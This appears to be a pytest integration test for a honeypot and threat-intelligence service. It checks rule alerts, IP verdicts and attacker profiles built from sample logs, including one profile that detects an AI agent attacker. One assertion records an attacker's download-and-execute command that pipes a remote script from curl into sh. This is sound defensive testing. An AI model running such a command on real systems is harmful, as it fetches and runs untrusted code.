import os
from datetime import datetime, timedelta

import log_parser
import rule_engine
import threatIntel
from conftest import REPO

SENSOR = "sensor-1"


def test_from_log_files_to_verdicts(client, db, now):
    state = {}
    modules = {name: "enabled" for name in log_parser.MODULE_PARSERS}
    events = log_parser.parse_all_modules(str(REPO / "tests" / "samples"), modules, state)
    now -= timedelta(minutes=now.minute % 3)
    newest = max(datetime.fromisoformat(e["timestamp"].replace("Z", "+00:00")) for e in events)
    for event in events:
        moment = datetime.fromisoformat(event["timestamp"].replace("Z", "+00:00")) + (now - newest)
        event["timestamp"] = rule_engine._format_utc_iso(moment)

    db["sensors"].insert_one({"sensor_id": SENSOR})
    response = client.post("/api/ingest", json={"sensor_id": SENSOR, "batch": events},
                           headers={"X-SSL-Client-CN": SENSOR})
    assert response.get_json() == {"status": "ok", "ingested": len(events), "duplicates": 0}

    summary = rule_engine.run_due_rules(now=now, mongo_uri=os.environ["MONGO_URI"], db_name=db.name)
    assert summary["executed"] == summary["due"] == len(rule_engine.load_rules())
    triggered = {}
    for alert in db["alerts"].find():
        triggered.setdefault(alert["ip"], set()).add(alert["rule_id"])
    assert triggered == {
        "203.0.113.10": {"MLS008", "MLS009", "MLS010"},
        "203.0.113.20": {"MLS003", "MLS004"},
        "203.0.113.30": {"MLS006", "MLS047"},
        "203.0.113.40": {"MLS007", "MLS049"},
        "203.0.113.50": {"MLS014"},
        "203.0.113.60": {"MLS011", "MLS015"},
        "203.0.113.70": {"MLS001", "MLS015"},
        "203.0.113.80": {"MLS016", "MLS017", "MLS018"},
        "203.0.113.81": {"MLS016"},
        "203.0.113.90": {"MLS024"},
        "203.0.113.91": {"MLS024", "MLS025"},
        "203.0.113.95": {"MLS026", "MLS027"},
        "198.51.100.95": {"MLS026"},
        "203.0.113.100": {"MLS034", "MLS037"},
        "203.0.113.101": {"MLS028", "MLS034"},
        "203.0.113.110": {"MLS035", "MLS036"},
    }

    threatIntel.recompute_threats(db)
    verdicts = {t["ip"]: t["verdict"] for t in client.get("/api/threats").get_json()}
    assert verdicts == {
        "203.0.113.10": "malicious",
        "203.0.113.20": "malicious",
        "203.0.113.30": "suspicious",
        "203.0.113.40": "suspicious",
        "203.0.113.50": "suspicious",
        "203.0.113.60": "malicious",
        "203.0.113.70": "malicious",
        "203.0.113.80": "malicious",
        "203.0.113.81": "suspicious",
        "203.0.113.90": "suspicious",
        "203.0.113.91": "malicious",
        "203.0.113.95": "malicious",
        "198.51.100.95": "benign",
        "198.51.100.90": "benign",
        "198.51.100.30": "benign",
        "198.51.100.80": "benign",
        "198.51.100.96": "benign",
        "203.0.113.100": "malicious",
        "203.0.113.101": "malicious",
        "203.0.113.110": "malicious",
        "203.0.113.111": "benign",
        "198.51.100.100": "benign",
        "198.51.100.110": "benign",
    }

    profile = client.get("/api/attackers/203.0.113.10").get_json()
    assert [c["command"] for s in profile["sessions"] for c in s["commands"]] == [
        "id", "curl http://198.51.100.200/x.sh | sh"]

    profile = client.get("/api/attackers/203.0.113.95").get_json()
    assert [c["command"] for s in profile["sessions"] for c in s["commands"]] == [
        "list_servers", 'read_file {"path": "inventory.ini"}']
    assert [c["label"] for c in profile["agent_clues"]] == ["AI tool declared", "MCP tools used"]
    assert profile["bait"][0]["user"] == "svc-report" and profile["bait"][0]["used_at"] is None
    assert client.get("/api/attackers/203.0.113.10").get_json()["agent_clues"] == []

    session, = client.get("/api/attackers/203.0.113.100").get_json()["sessions"]
    assert (session["protocol"], session["failed_logins"], session["successful_logins"]) == ("mysql", 2, 1)
    assert [c["tags"] for c in session["commands"]] == [["recon"], ["destruction"]]
    session, = client.get("/api/attackers/203.0.113.110").get_json()["sessions"]
    assert [c["tags"] for c in session["commands"]] == [["recon"], ["persistence"], ["download"]]

    assert rule_engine.run_due_rules(now=now, mongo_uri=os.environ["MONGO_URI"], db_name=db.name)["alerts"] == 0
